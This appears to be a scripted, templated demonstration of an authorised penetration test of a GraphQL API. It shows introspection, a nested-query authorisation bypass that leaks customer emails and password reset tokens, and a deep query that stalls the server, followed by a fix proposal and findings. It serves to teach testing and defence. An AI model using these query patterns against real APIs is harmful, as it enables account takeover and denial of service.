%title GraphQL
%about an API that answers more than was asked
%group testing
%let api = https://api-test.@{dom}/graphql
%let n = int 1200 9000
%log api test of @{Org}, test environment, two accounts of our own
%cd ~/work/@{org}-graphql
$ mkdir -p work/@{org}-graphql && cd $_ && pass show @{org}/tester1 | head -1 > t1 && pass show @{org}/tester2 | head -1 > t2
$ curl -s @{api} -H 'content-type: application/json' -d '{"query":"{ __typename }"}'
%wait .2 .6
{"data":{"__typename":"Query"}}
%thought alive. does it also tell what it can do
$ curl -s @{api} -H 'content-type: application/json' -d @introspection.json > schema.json; jq -r '.data.__schema.types[] | select(.kind=="OBJECT") | .name' schema.json | grep -v ^__ | paste -sd' ' | fold -sw 90
%wait .5 1.2
Query Mutation User Order OrderLine Address Invoice Payment Ticket Message Product 
Review Employee AuditEvent Coupon FeatureFlag
%thought the whole map, without logging in. Employee and AuditEvent are not for customers i think
$ jq -r '.data.__schema.types[] | select(.name=="User" or .name=="Ticket") | .name as $t | .fields[] | $t + "." + .name + ": " + (.type.name // .type.ofType.name)' schema.json
User.id: ID
User.email: String
User.name: String
User.orders: Order
User.tickets: Ticket
User.@{yellow resetToken}: String
Ticket.id: ID
Ticket.subject: String
Ticket.author: User
Ticket.assignee: Employee
%thought resetToken as a field. who would ever have to ask for that
%vim gql.py
"""One query, as one of my two test users."""
import json
import sys

import requests


def ask(query, who="t1", **variables):
    r = requests.post("@{api}",
                      json={"query": query, "variables": variables},
                      headers={"authorization": "Bearer " + open(who).read().strip()})
    return r.json()


if __name__ == "__main__":
    print(json.dumps(ask(sys.argv[1], *(sys.argv[2:3])), indent=1))
%end
$ python3 gql.py '{ me { id name email } }' t1; python3 gql.py '{ me { id } }' t2 | grep id
%wait .4 .9
{
 "data": {
  "me": {
   "id": "@{n}",
   "name": "Tester One",
   "email": "tester1@@{dom}"
  }
 }
}
   "id": "@{calc n + 1}"
$ python3 gql.py '{ user(id: "@{calc n + 1}") { email } }' t1
%wait .3 .7
{
 "data": {
  "user": null
 },
 "errors": [ { "message": "@{green not allowed}", "path": ["user"] } ]
}
%thought good, the front door is closed. but it is a graph, so there is always a way around the house
$ python3 gql.py '{ me { tickets { id author { id } assignee { name tickets { author { id email } } } } } }' t1 | grep -c '"email"'
%wait .8 2
@{int 180 420}
%thought me, my ticket, the employee who answers it, all their tickets, all those customers. nobody checked the third step
$ python3 gql.py '{ me { tickets { assignee { tickets { author { id email resetToken } } } } } }' t1 | grep -A2 '"id": "@{calc n + 1}"'
%wait .8 2
         "id": "@{calc n + 1}",
         "email": "tester2@@{dom}",
         "resetToken": @{red "@{hex 32}"}
%thought and the reset token with it. that is every account that ever asked for help. only looked at tester2, stop here
%thought one more: how deep may a question be
$ time python3 -c "
%+ from gql import ask
%+ q = 'id'
%+ for i in range(7): q = 'tickets { author { ' + q + ' } }'
%+ print(str(ask('{ me { ' + q + ' } }'))[:80])"
%wait 9 14
{'errors': [{'message': 'upstream timeout'}]}

real	0m@{int 10 13}.@{int 100 900}s
user	0m0.2@{int 10 90}s
sys	0m0.03@{int 0 9}s
%thought seven levels and the server is busy for ten seconds. one laptop would be enough to stop it. not going to try eight
$ grep -rn 'resetToken\|def resolve_author' ~/src/api/schema/ | head
/home/@{me}/src/api/schema/user.py:31:    resetToken = String()  # needed by the mail job
/home/@{me}/src/api/schema/ticket.py:22:    def resolve_author(self, info):
%vim proposal.md
# Proposal

1. Check who is asking in `User` itself, not at the entrance. Every road
   through the graph ends there.
2. Remove `resetToken` from the schema. The mail job can read the database.
3. At most five levels deep, and a price per query.
4. Introspection only for employees. It is not a fix, but it helps.
%end
%notes
HIGH  every customer that has a ticket is readable, through the employee who answers it
HIGH  reset token is in the answer = take over any of those accounts
MED   deep queries stop the server
called @{first3}, field goes out of the schema today
%end
$ shred -u t1 t2
%shownotes
